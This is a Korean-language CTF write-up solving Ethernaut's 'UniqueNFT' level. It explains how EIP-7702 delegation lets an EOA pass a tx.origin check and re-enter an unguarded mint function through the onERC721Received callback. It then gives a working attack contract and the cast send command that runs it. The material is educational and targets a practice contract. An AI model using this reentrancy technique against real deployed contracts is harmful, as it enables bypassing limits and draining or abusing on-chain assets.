---
{"title":"38. UniqueNFT","date":"2026-12-11","category":"ctf","section":["ethernaut 문제 올클리어"],"tags":["Ethernaut","Web3","Solidity"],"summary":"Ethernaut UniqueNFT 풀이."}
---


## 상위

- [ethernaut 문제 올클리어](/posts/2026-12-11-ethernaut.html)

# 38. UniqueNFT

````challenge
Welcome to UniqueNFT, where any user can get its very own shiny digital badge.

Humans with EOAs? You mint for free, no questions asked. Proof of Humanity for the win!

Smart contracts? Sorry bots, pay the toll –> one whole ether!

But here’s the twist: one badge per address, no greedy hoarding allowed.

And forget about trading, these things stick like glue.

It’s like blockchain tattoos, once it’s yours, it’s yours forever.

Think you can outsmart the rules and own more a single NFT? Prove it.
````

````solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import { ERC721 } from "openzeppelin-contracts-v5.4.0/token/ERC721/ERC721.sol";
import { ERC721Utils } from "openzeppelin-contracts-v5.4.0/token/ERC721/utils/ERC721Utils.sol";
import { ReentrancyGuard } from "openzeppelin-contracts-v5.4.0/utils/ReentrancyGuard.sol";

contract UniqueNFT is ERC721, ReentrancyGuard {

    uint256 public tokenId;

    constructor() ERC721("UniqueNFT", "UNFT") {}

    /// @notice Function to mint NFTs for smart contracts only
    /// @notice Smart contracts need to pay a fee to mint the NFT
    /// @dev Has reentrancy protection just in case the smart contract would try to do some bad stuff
    function mintNFTSmartContract() external payable nonReentrant returns(uint256 mintedNFT) {
        require(msg.value == 1 ether, "fee not sent");
        mintedNFT = _mintNFT();
    }

    /// @notice Function to mint NFTs for EOAs only
    /// @notice EOAs are exempt from minting the NFT
    function mintNFTEOA() external returns(uint256 mintedNFT) {
        require(tx.origin == msg.sender, "not an EOA");
        mintedNFT = _mintNFT();
    }

    function _mintNFT() private returns(uint256) {
        require(balanceOf(msg.sender) == 0, "only one unique NFT allowed");
        uint256 _tokenId = tokenId++;
        ERC721Utils.checkOnERC721Received(address(0), address(0), msg.sender, _tokenId, "");
        _mint(msg.sender, _tokenId);
        return _tokenId;
    }

    function _update(address to, uint256 _tokenId, address auth) internal override returns (address) {
        address from = super._update(to, _tokenId, auth);
        require(from == address(0), "transfers not allowed");
        return from;
    }
}
````

## 취약점 : 재진입 + EIP-7702

````solidity
require(balanceOf(msg.sender) == 0);                     
ERC721Utils.checkOnERC721Received(..., msg.sender, ...); 
_mint(msg.sender, _tokenId);                             
````

- 2번째 줄에서 msg.sender에 코드가 있으면 onERC721Received가 호출됀다. 이 시점에는 세번째 줄 민팅 전이라 잔액이 아직 0이다.
- 그 안에서 mintNFTEOA()를 다시 부르면 1번째 줄 검사를 또 통과해요. mintNFTEOA에는 nonReentrant가 없다.
- 원래 EOA는 코드가 없어서 2번째 줄이 실행되지 않고, 컨트랙트는 tx.origin == msg.sender 검사에 걸린다.
- 그런데 EIP-7702로 위임한 EOA는 둘 다 만족한다. EOA라서 tx.origin == msg.sender이고, 동시에 코드가 있어서 콜백도 받는다.

그럼 이제 어떻게 터트리냐인데, 조건을 다시 정리해보면 이렇다.

1. tx.origin == msg.sender 여야 한다 → EOA여야 함
2. 근데 콜백(onERC721Received)을 받으려면 msg.sender한테 코드가 있어야 한다 → 컨트랙트여야 함

원래라면 둘 중 하나밖에 안 되는 게 맞다. EOA는 코드가 없으니까 콜백이 안 오고, 컨트랙트는 tx.origin 검사에서 막힌다.

근데 EIP-7702가 나오면서 얘기가 달라졌다.

7702는 EOA가 "내 코드는 저 컨트랙트 코드로 쳐줘" 하고 위임(delegate)할 수 있게 해주는 기능이다. 위임하면 EOA 주소에 이런 코드가 박힌다.

0xef0100 + 위임할 컨트랙트 주소

그러면 내 EOA는

- 여전히 EOA라서 내가 직접 보낸 트랜잭션이면 tx.origin == msg.sender 통과
- 동시에 코드가 있어서 onERC721Received 콜백도 받음

둘 다 된다...? 이 문제는 딱 이걸 노린 것 같다.

공격 흐름은 이렇게 잡았다.

player(EOA, 7702로 공격 코드 위임)
 └ mintNFTEOA()                       ← 1번째 민팅 시도
    └ balanceOf(player) == 0 통과
    └ player.onERC721Received() 콜백
       └ mintNFTEOA()                 ← 재진입
          └ balanceOf(player) == 0 또 통과 (아직 민팅 전이라)
          └ player.onERC721Received() 콜백 → 이번엔 그냥 리턴
          └ _mint(player, 1)
    └ _mint(player, 0)

민팅이 콜백 뒤에 있어서 잔액 체크가 두 번 다 0으로 통과한다. mintNFTSmartContract에는 nonReentrant가 붙어 있는데 정작 mintNFTEOA에는 없다.

위임할 공격 컨트랙트는 이렇게 짰다.

````solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

interface IUniqueNFT {
    function mintNFTEOA() external returns (uint256);
}

contract UniqueAttack {
    function attack(address nft) external {
        require(msg.sender == address(this), "only self");
        IUniqueNFT(nft).mintNFTEOA();
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        bool entered;
        assembly { entered := tload(0) }
        if (!entered) {
            assembly { tstore(0, 1) }
            IUniqueNFT(msg.sender).mintNFTEOA();
        }
        return this.onERC721Received.selector;
    }
}
````

포인트 몇 개

- 위임하면 이 코드가 player 주소에서 돌아간다. 그래서 address(this)가 player고, mintNFTEOA를 부를 때 msg.sender도 player다
- 재진입은 딱 한 번만 하면 된다(2개면 클리어). 무한으로 들어가면 안 되니까 플래그를 하나 뒀다.
- 근데 플래그를 일반 storage에 두면 player 계정 스토리지에 찌꺼기가 남는다. 그래서 transient storage(tstore/tload)를 썼다. 트랜잭션 끝나면 알아서 날아간다.
- attack은 아무나 못 부르게 자기 자신만 호출 가능하게 막았다. 내 EOA에 박히는 코드니까 이 정도는 해두는 게 맞는 것 같다.

여기서 문제가 하나 있었다.

MetaMask로는 이 위임을 못 한다. MetaMask는 자기네 스마트 계정 컨트랙트로만 위임을 허락해준다. 실제로 내 player 주소에는 이미 MetaMask 위임 코드가 박혀 있었다.

````
0xef010063c0c19a282a1b52b07dd5a65b58948a07dae32b
````


그래서 Foundry의 cast로 직접 보냈다. cast send에 --auth 옵션을 주면 7702 위임 서명이랑 함수 호출을 트랜잭션 하나로 보낼 수 있다.

````
cast send <player주소> "attack(address)" <인스턴스주소> --auth <UniqueAttack주소> --private-key <player키> --rpc-url <Sepolia RPC>
````

to가 player 자기 자신인 게 포인트다. 위임이 먼저 적용되고, 그다음 player 주소의 attack()이 실행된다.
